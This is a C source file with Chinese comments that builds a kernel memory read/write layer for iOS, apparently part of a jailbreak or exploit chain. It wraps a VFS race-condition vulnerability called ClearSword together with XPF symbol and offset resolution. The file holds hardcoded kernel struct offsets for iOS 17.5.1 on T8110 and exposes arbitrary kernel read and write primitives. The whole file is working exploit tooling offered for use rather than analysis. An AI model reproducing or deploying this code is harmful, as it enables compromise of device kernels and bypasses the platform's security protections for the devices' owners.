//
//  KRW.c
//  内核读写层实现（ClearSword 提供原语 + XPF 提供符号/偏移）
//
//  数据流
//  ------
//  1. XPF 从 kernelcache 解析内核符号（allproc / ptov_table / pointer_mask）
//     和结构体偏移（vm_map.pmap / task.itk_space / proc.struct_size）
//  2. ClearSword 的 VFS 竞态漏洞拿物理内存读写
//  3. 本层把两者接起来：用 XPF 的符号地址 + ClearSword 的读写原语
//

#include "KRW.h"
#include "xpf_bridge.h"
#include <string.h>
#include <stdio.h>
#include <stdlib.h>

// 来自 clearsword_bridge.c
extern int  CSBridgeInitWithKernelcache(const char *kernelcachePath);
extern int  CSBridgeRead(uint64_t kaddr, void *buf, size_t len);
extern int  CSBridgeWrite(uint64_t kaddr, const void *buf, size_t len);
extern void CSBridgeDeinit(void);
extern int  CSBridgeIsReady(void);
extern int  CSBridgeUsedXPF(void);

// ── 全局状态 ──
static KRWOffsets g_off = {0};
static int        g_ready = 0;

// 供 MemoryReader.c 用
uint64_t g_krw_kvirt_base = 0;
uint64_t g_krw_kphys_base = 0;
uint64_t g_krw_kphys_size = 0;
uint64_t g_krw_pointer_mask = 0x0000FFFFFFFFFFFFULL;

// ── 结构体字段偏移 ──
//
// 优先用 XPF 解析的值，失败才用硬编码。
// 硬编码值来源：kernelcache 反推（iOS 17.5.1 / T8110）
//
static void setup_offsets(void)
{
    // 先用 kernelcache 反推的可信值打底
    g_off.proc_p_list_next = 0x00;
    g_off.proc_p_pid       = 0x60;
    g_off.proc_p_comm      = 0x2BD;
    g_off.proc_task        = 0x10;

    g_off.task_vm_map      = 0x28;
    g_off.task_itk_space   = 0x2E0;

    g_off.vm_map_pmap            = 0x48;
    g_off.vm_map_hdr_links_next  = 0x10;
    g_off.vm_map_entry_next      = 0x00;
    g_off.vm_map_entry_start     = 0x08;
    g_off.vm_map_entry_end       = 0x10;

    g_off.pmap_ttep        = 0x08;

    // 用 XPF 的值覆盖（如果可用）
    if (XPFIsReady()) {
        uint64_t v;

        v = XPFOffsetGet(XPF_OFF_TASK_MAP);
        if (v) g_off.task_vm_map = (uint32_t)v;

        v = XPFGetTaskItkSpace();
        if (v) g_off.task_itk_space = (uint32_t)v;

        v = XPFGetVmMapPmap();
        if (v) g_off.vm_map_pmap = (uint32_t)v;

        v = XPFGetProcStructSize();
        if (v) {
            fprintf(stderr, "[KRW] proc 结构体大小 = 0x%llX\n", (unsigned long long)v);
        }

        fprintf(stderr, "[KRW] 已用 XPF 覆盖结构体偏移\n");
    } else {
        fprintf(stderr, "[KRW] XPF 不可用，使用硬编码偏移（可能 panic）\n");
    }
}

// ── 生命周期 ──
KRWStatus KRWInit(const char *kernelcachePath)
{
    if (g_ready) return KRW_OK;

    fprintf(stderr, "[KRW] 初始化内核读写\n");
    fprintf(stderr, "[KRW]   kernelcache: %s\n",
            kernelcachePath && kernelcachePath[0] ? kernelcachePath : "(未提供)");

    // 1) 跑 XPF + ClearSword 漏洞
    if (CSBridgeInitWithKernelcache(kernelcachePath) != 0) {
        fprintf(stderr, "[KRW] ✗ 初始化失败\n");
        return KRW_ERR_INIT_FAILED;
    }
    fprintf(stderr, "[KRW] ✓ kernel R/W 原语已建立\n");

    // 2) 填结构体偏移（含 XPF 覆盖）
    setup_offsets();

    // 3) 从 XPF 拿内核符号
    if (XPFIsReady()) {
        uint64_t allproc = XPFGetAllproc();
        uint64_t ptov    = XPFGetPtovTable();
        uint64_t mask    = XPFGetPointerMask();

        fprintf(stderr, "[KRW] XPF 符号:\n");
        fprintf(stderr, "[KRW]   allproc      = 0x%llX\n", (unsigned long long)allproc);
        fprintf(stderr, "[KRW]   ptov_table   = 0x%llX\n", (unsigned long long)ptov);
        fprintf(stderr, "[KRW]   pointer_mask = 0x%llX\n", (unsigned long long)mask);

        if (mask) {
            g_krw_pointer_mask = mask;
        }

        g_off.allproc = allproc;
    } else {
        fprintf(stderr, "[KRW] 没有 XPF 符号，allproc 需要运行时扫描\n");
        g_off.allproc = 0;
    }

    g_off.kernel_base  = 0;
    g_off.kernel_slide = 0;

    g_ready = 1;
    return KRW_OK;
}

bool KRWIsReady(void) { return g_ready != 0; }

const KRWOffsets *KRWGetOffsets(void) { return &g_off; }

void KRWDeinit(void)
{
    CSBridgeDeinit();
    memset(&g_off, 0, sizeof(g_off));
    g_ready = 0;
}

// ── 原语 ──
KRWStatus KRWRead(uint64_t kaddr, void *buf, size_t len)
{
    if (!g_ready)  return KRW_ERR_NOT_READY;
    if (!kaddr || !buf || !len) return KRW_ERR_BADADDR;
    if (CSBridgeRead(kaddr, buf, len) != 0) return KRW_ERR_READ;
    return KRW_OK;
}

KRWStatus KRWWrite(uint64_t kaddr, const void *buf, size_t len)
{
    if (!g_ready)  return KRW_ERR_NOT_READY;
    if (!kaddr || !buf || !len) return KRW_ERR_BADADDR;
    if (CSBridgeWrite(kaddr, buf, len) != 0) return KRW_ERR_WRITE;
    return KRW_OK;
}
